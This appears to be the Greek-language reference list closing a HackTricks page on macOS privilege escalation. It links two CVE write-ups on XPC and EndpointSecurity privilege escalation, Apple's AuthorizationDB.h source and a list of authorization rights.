- [7] [CVE-2025-55076 – Τοπική κλιμάκωση προνομίων στην υπηρεσία XPC InstallationHelper του Plugin Alliance](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: Κλιμάκωση προνομίων στο πλαίσιο EndpointSecurity της Apple (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Ανοιχτός κώδικας Apple — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Αναφορά δικαιωμάτων εξουσιοδότησης (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
